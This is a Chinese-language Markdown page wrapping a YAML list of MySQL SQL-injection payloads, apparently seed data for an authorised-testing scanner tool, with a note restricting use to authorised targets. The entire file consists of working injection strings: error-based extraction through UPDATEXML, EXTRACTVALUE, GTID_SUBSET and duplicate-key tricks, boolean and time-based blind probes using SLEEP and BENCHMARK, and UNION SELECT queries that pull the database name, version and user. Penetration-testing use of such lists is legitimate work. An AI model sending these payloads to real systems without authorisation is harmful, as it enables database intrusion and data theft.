# MySQL SQL 注入载荷

按 DBMS 标记的 MySQL 报错、布尔与利用载荷。

字段说明：`raw` 为载荷字符串，`ctx` 为适用上下文，`dbms` 为目标数据库，`indicator` 为响应命中特征，其余字段为上游分组的变体标注。载荷仅用于已授权目标，发送前先确认授权范围与影响预算。

```yaml
# MySQL-specific SQLi payloads (dbms-tagged, layered via generate_for_dbms)
seeds:
  sqli:
    error:
      - raw: "' AND GTID_SUBSET(CONCAT(0x7e,(SELECT DATABASE())),0x7e)-- "
        dbms: "MySQL"
        ctx: ["string"]
      - raw: "' AND UPDATEXML(1,CONCAT(0x7e,(SELECT DATABASE())),1)-- "
        dbms: "MySQL"
        ctx: ["string"]
      - raw: "' AND EXTRACTVALUE(1,CONCAT(0x7e,(SELECT version())))#"
        dbms: "MySQL"
        ctx: ["string"]
      - raw: "1 AND UPDATEXML(1,CONCAT(0x7e,user()),1)-- "
        dbms: "MySQL"
        ctx: ["numeric"]
    boolean_true:
      - raw: "' AND IF(1=1,1,0)-- "
        dbms: "MySQL"
        ctx: ["string"]
      - raw: "1 AND IF(1=1,1,0)-- "
        dbms: "MySQL"
        ctx: ["numeric"]
    boolean_false:
      - raw: "' AND IF(1=2,1,0)-- "
        dbms: "MySQL"
        ctx: ["string"]
      - raw: "1 AND IF(1=2,1,0)-- "
        dbms: "MySQL"
        ctx: ["numeric"]
    error:
      - raw: "' AND (SELECT 1 FROM (SELECT COUNT(*),CONCAT((SELECT DATABASE()),FLOOR(RAND(0)*2))x FROM information_schema.tables GROUP BY x)a)-- "
        dbms: "MySQL"
        ctx: ["string"]
      - raw: "' AND (SELECT * FROM (SELECT 1)j JOIN (SELECT 2)k)-- "
        dbms: "MySQL"
        ctx: ["string"]
      - raw: "1' AND 1=1 UNION SELECT 1,2,3 INTO @a,@b,@c-- "
        dbms: "MySQL"
        ctx: ["numeric"]
    boolean_true:
      - raw: "' AND 1=1 AND SUBSTR((SELECT DATABASE()),1,1)>'a'-- "
        dbms: "MySQL"
        ctx: ["string"]
    boolean_false:
      - raw: "' AND 1=2 AND SUBSTR((SELECT DATABASE()),1,1)>'a'-- "
        dbms: "MySQL"
        ctx: ["string"]
    time_mysql:
      - raw: "' AND (SELECT COUNT(*) FROM (SELECT SLEEP(3))a)-- "
        dbms: "MySQL"
      - raw: "1' AND SLEEP(3) AND '1'='1"
        dbms: "MySQL"
      - raw: "' AND BENCHMARK(10000000,SHA1('x'))-- "
        dbms: "MySQL"
    union:
      - raw: "' UNION SELECT @@version,2,3-- "
        dbms: "MySQL"
        ctx: ["string"]
      - raw: "' UNION SELECT user(),2,3-- "
        dbms: "MySQL"
        ctx: ["string"]
      - raw: "1 UNION SELECT version(),2,3-- "
        dbms: "MySQL"
        ctx: ["numeric"]
```

整理自 aimy-skill 的 `payload_seeds/mysql.yml`（MIT，Copyright (c) 2026 yangdada863）。原 YAML 内容未改动，仅包入 Markdown。来源与许可见 `docs/third-party/aimy-skill/`。
